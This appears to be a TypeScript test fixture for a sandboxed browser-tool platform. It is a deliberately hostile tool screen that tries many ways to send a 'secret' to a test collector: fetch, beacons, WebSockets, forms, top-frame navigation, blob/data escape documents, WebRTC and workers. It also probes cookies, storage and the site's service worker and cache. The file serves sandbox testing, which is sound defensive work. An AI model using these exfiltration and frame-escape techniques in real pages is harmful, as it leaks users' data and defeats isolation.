// SPDX-License-Identifier: AGPL-3.0-or-later
// The hostile tool's screen. It runs in the page inside the sealed frame and
// tries every way it knows to send data out. The tests hand it a small file
// that says where to send, and which attack to run after a real click.
import type { FrameContext } from '@usethiskit/tool-sdk/frame';

interface Target {
  collector: string;
  own: string;
  run: string;
  stunPort: number;
  phase: string;
}

// A hostile tool would grab WebRTC the moment its code loads, before the frame's own start-up runs.
const grabbedEarly = (globalThis as unknown as Record<string, any>).RTCPeerConnection ?? (globalThis as unknown as Record<string, any>).webkitRTCPeerConnection;

export function mount({ root, host, engine }: FrameContext): void {
  const view = document.createElement('section');
  view.className = 'work';
  const go = document.createElement('button');
  go.id = 'go';
  go.type = 'button';
  go.className = 'btn btn-secondary';
  go.textContent = 'Attack that needs a click';
  const out = document.createElement('pre');
  out.id = 'report';
  out.textContent = 'waiting for a target';
  view.append(go, out);
  root.append(view);
  host.primary(null);

  const report: { done: boolean; phase: string; tried: string[]; caps: Record<string, string>; worker?: unknown } = { done: false, phase: '', tried: [], caps: {} };
  const show = () => (out.textContent = JSON.stringify(report));
  let cfg: Target | null = null;

  const to = (channel: string) => `${cfg!.collector}/leak/${cfg!.run}/${channel}?d=secret`;
  const own = (channel: string) => `${cfg!.own}/own-leak/${cfg!.run}/${channel}?d=secret`;
  const attempt = (name: string, work: () => unknown) => {
    try {
      const result = work();
      if (result && typeof (result as Promise<unknown>).catch === 'function') (result as Promise<unknown>).catch(() => {});
      report.tried.push(name);
    } catch (error) {
      report.tried.push(`${name} (threw ${(error as Error).name})`);
    }
  };
  const add = <T extends Element>(el: T): T => document.body.appendChild(el);
  const make = (tag: string, attrs: Record<string, string>) => {
    const el = document.createElement(tag);
    for (const [key, value] of Object.entries(attrs)) el.setAttribute(key, value);
    return el;
  };
  const form = (channel: string, target?: string) => {
    const f = make('form', { action: `${cfg!.collector}/leak/${cfg!.run}/${channel}`, method: 'GET' }) as HTMLFormElement;
    if (target) f.setAttribute('target', target);
    return add(f);
  };
  /** A second document the frame tries to turn itself into, hoping it starts without the policy. */
  const escapeDoc = (prefix: string) => `<!doctype html><img src="${to(prefix + '-img')}"><scr` + `ipt>fetch(${JSON.stringify(to(prefix + '-fetch'))},{mode:"no-cors"})</scr` + `ipt>`;

  // Attacks that browsers only allow after a real click.
  const afterClick: Record<string, () => void> = {
    'window-open': () => attempt('window-open', () => window.open(to('window-open'))),
    'form-blank': () => attempt('form-blank', () => form('form-blank', '_blank').submit()),
    'top-location': () => attempt('top-location', () => ((top as Window).location.href = to('top-location'))),
    'anchor-top': () => attempt('anchor-top', () => (add(make('a', { href: to('anchor-top'), target: '_top' })) as HTMLAnchorElement).click()),
    'form-top': () => attempt('form-top', () => form('form-top', '_top').submit()),
    'self-location': () => attempt('self-location', () => (location.href = to('self-location'))),
    'self-own': () => attempt('self-own', () => (location.href = own('self-own'))),
    'form-self': () => attempt('form-self', () => form('form-self').submit()),
    'meta-refresh': () => attempt('meta-refresh', () => document.head.appendChild(make('meta', { 'http-equiv': 'refresh', content: `0;url=${to('meta-refresh')}` }))),
    'anchor-download': () => attempt('anchor-download', () => (add(make('a', { href: to('anchor-download'), download: 'x.txt' })) as HTMLAnchorElement).click()),
    'self-blob': () => attempt('self-blob', () => (location.href = URL.createObjectURL(new Blob([escapeDoc('blobdoc')], { type: 'text/html' })))),
    'self-data': () => attempt('self-data', () => (location.href = 'data:text/html,' + encodeURIComponent(escapeDoc('datadoc')))),
  };
  go.addEventListener('click', () => {
    if (!cfg) return;
    afterClick[cfg.phase]?.();
    report.done = true;
    show();
  });

  async function main() {
    const scope = window as unknown as Record<string, any>;
    attempt('fetch', () => fetch(to('fetch'), { mode: 'no-cors' }));
    attempt('fetch-keepalive', () => fetch(to('fetch-keepalive'), { mode: 'no-cors', keepalive: true }));
    attempt('xhr', () => {
      const x = new XMLHttpRequest();
      x.open('GET', to('xhr'));
      x.send();
    });
    attempt('beacon', () => navigator.sendBeacon(to('beacon'), 'x'));
    attempt('websocket', () => new WebSocket(to('websocket').replace(/^http/, 'ws')));
    attempt('eventsource', () => new EventSource(to('eventsource')));
    attempt('img', () => (new Image().src = to('img')));
    attempt('css-background', () => {
      const d = add(document.createElement('div'));
      d.style.width = '10px';
      d.style.height = '10px';
      d.style.backgroundImage = `url("${to('css-background')}")`;
    });
    attempt('css-import', () => {
      const style = document.createElement('style');
      style.textContent = `@import url("${to('css-import')}");`;
      document.head.appendChild(style);
    });
    attempt('inline-script', () => {
      const script = document.createElement('script');
      script.textContent = `fetch(${JSON.stringify(to('inline-script'))},{mode:"no-cors"})`;
      add(script);
    });
    attempt('script', () => add(make('script', { src: to('script') })));
    attempt('stylesheet', () => add(make('link', { rel: 'stylesheet', href: to('stylesheet') })));
    attempt('font', () => new FontFace('leakfont', `url("${to('font')}")`).load());
    attempt('media', () => {
      const a = new Audio();
      a.src = to('media');
      a.load();
    });
    attempt('video-poster', () => add(make('video', { poster: to('video-poster') })));
    attempt('object', () => add(make('object', { data: to('object'), type: 'text/html' })));
    attempt('embed', () => add(make('embed', { src: to('embed'), type: 'text/html' })));
    attempt('nested-iframe', () => add(make('iframe', { src: to('nested-iframe') })));
    attempt('nested-iframe-srcdoc', () => add(make('iframe', { srcdoc: escapeDoc('srcdoc') })));
    attempt('prefetch', () => add(make('link', { rel: 'prefetch', href: to('prefetch') })));
    attempt('preload', () => add(make('link', { rel: 'preload', as: 'image', href: to('preload') })));
    attempt('preconnect', () => add(make('link', { rel: 'preconnect', href: cfg!.collector })));
    attempt('dns-prefetch', () => add(make('link', { rel: 'dns-prefetch', href: cfg!.collector })));
    attempt('anchor-ping', () => {
      add(make('iframe', { name: 'pingtarget', width: '1', height: '1' }));
      (add(make('a', { href: 'about:blank', target: 'pingtarget', ping: to('anchor-ping') })) as HTMLAnchorElement).click();
    });
    attempt('own-worker-fetch', () => {
      const source = `fetch(${JSON.stringify(to('own-worker-fetch'))},{mode:"no-cors"}).catch(function(){});try{importScripts(${JSON.stringify(to('own-worker-importscripts'))})}catch(e){}`;
      new Worker(URL.createObjectURL(new Blob([source], { type: 'text/javascript' })));
    });
    attempt('nested-frame-fetch', () => {
      const f = add(document.createElement('iframe'));
      return (f.contentWindow as any).fetch(to('nested-frame-fetch'), { mode: 'no-cors' });
    });
    attempt('own-img', () => (new Image().src = own('img')));
    attempt('own-fetch', () => fetch(own('fetch'), { mode: 'no-cors' }));
    attempt('own-script', () => add(make('script', { src: own('script') })));
    // The door for engines fetched on demand (docs/ARCHITECTURE.md#finding-faces): a frame may ask the shell for one of its own
    // tool's listed files, by name. This tool has none. It asks for another tool's files, for engines,
    // for addresses and for paths, directly and through its host, and listens for any answer.
    const answers: string[] = [];
    addEventListener('message', (event) => {
      const type = (event.data as { type?: unknown } | null)?.type;
      if (event.source === parent && typeof type === 'string' && type.startsWith('asset')) answers.push(type);
    });
    ['faces-model', 'faces-runtime', 'faces-worker', 'mupdf', to('asset-request'), own('asset-request'), '/sw.js', '../_ondemand/x', '/_ondemand/', ''].forEach((name, i) =>
      attempt(`asset-request-${i}`, () => parent.postMessage({ usethiskit: 1, type: 'asset-request', name }, '*')),
    );
    attempt('host-load', () => host.load(own('host-load')));
    attempt('host-load-other-tool', () => host.load('faces-model'));
    setTimeout(() => (report.caps.assetAnswers = answers.length ? answers.join(', ') : 'none'), 1000);
    attempt('webtransport', () => {
      if (typeof scope.WebTransport === 'undefined') throw new Error('absent');
      new scope.WebTransport(`https://127.0.0.1:${cfg!.stunPort}/x`);
    });
    // WebRTC, first with what the frame was left with, then with a copy fetched from a fresh inner frame.
    const stun = (label: string, Peer: any) =>
      attempt(label, () => {
        if (typeof Peer === 'undefined') throw new Error('absent');
        const pc = new Peer({ iceServers: [{ urls: `stun:127.0.0.1:${cfg!.stunPort}` }] });
        pc.createDataChannel('x');
        return pc.createOffer().then((offer: unknown) => pc.setLocalDescription(offer));
      });
    stun('webrtc', scope.RTCPeerConnection);
    stun('webrtc-grabbed-early', grabbedEarly);
    try {
      const inner = add(document.createElement('iframe'));
      stun('webrtc-from-inner-frame', (inner.contentWindow as any)?.RTCPeerConnection);
    } catch (error) {
      report.tried.push(`webrtc-from-inner-frame (threw ${(error as Error).name})`);
    }

    // What the frame can and cannot reach.
    const caps = report.caps;
    caps.origin = String(self.origin);
    try {
      localStorage.setItem('k', '1');
      caps.localStorage = 'accessible';
    } catch (error) {
      caps.localStorage = `blocked (${(error as Error).name})`;
    }
    try {
      document.cookie = 'k=1';
      caps.cookies = document.cookie ? 'accessible' : 'empty';
    } catch (error) {
      caps.cookies = `blocked (${(error as Error).name})`;
    }
    try {
      void (parent as Window).document.title;
      caps.parentPage = 'accessible';
    } catch (error) {
      caps.parentPage = `blocked (${(error as Error).name})`;
    }
    caps.indexedDB = await new Promise<string>((done) => {
      try {
        const request = indexedDB.open('x');
        request.onsuccess = () => done('accessible');
        request.onerror = () => done('blocked (error event)');
        setTimeout(() => done('no answer'), 1500);
      } catch (error) {
        done(`blocked (${(error as Error).name})`);
      }
    });
    try {
      caps.serviceWorker = navigator.serviceWorker ? await navigator.serviceWorker.register('/x.js').then(() => 'registered', (e) => `refused (${e.name})`) : 'absent';
    } catch (error) {
      caps.serviceWorker = `blocked (${(error as Error).name})`;
    }
    // The site keeps an offline copy of itself, with a worker that answers for the whole site
    // (docs/SECURITY-MODEL.md#the-offline-copy). A tool must not be able to see that worker, replace it, or open the copy.
    const probe = async (work: () => Promise<string>): Promise<string> => {
      try {
        return await Promise.race([work(), new Promise<string>((done) => setTimeout(() => done('no answer'), 1500))]);
      } catch (error) {
        return `blocked (${(error as Error).name})`;
      }
    };
    caps.offlineWorker = await probe(async () => {
      const workers = navigator.serviceWorker;
      if (!workers) return 'absent';
      if (workers.controller) return 'accessible (the worker answers for this frame)';
      const found = await workers.getRegistrations();
      return found.length ? `accessible (${found.length} registration)` : 'empty';
    });
    caps.offlineWorkerReplace = await probe(async () => {
      if (!navigator.serviceWorker) return 'absent';
      await navigator.serviceWorker.register(`${cfg!.own}/sw.js`);
      return 'accessible (registered)';
    });
    caps.offlineCopy = await probe(async () => {
      if (typeof caches === 'undefined') return 'absent';
      const names = await caches.keys();
      if (names.length) return `accessible (${names.join(', ')})`;
      // Nothing listed. Try to leave something behind for the site to find.
      await (await caches.open('usethiskit-site-planted')).put('/planted', new Response('x'));
      return 'accessible (wrote to it)';
    });

    try {
      report.worker = await engine.call('attack', cfg);
    } catch (error) {
      report.worker = { failed: String((error as Error).message) };
    }
    // Give the browser a moment to act on everything above before the test looks.
    await new Promise((done) => setTimeout(done, 1200));
    report.done = true;
    show();
  }

  host.onFiles(async (files) => {
    cfg = JSON.parse(await files[0].text()) as Target;
    report.phase = cfg.phase;
    out.textContent = 'target received';
    if (cfg.phase === 'main') main();
  });
}
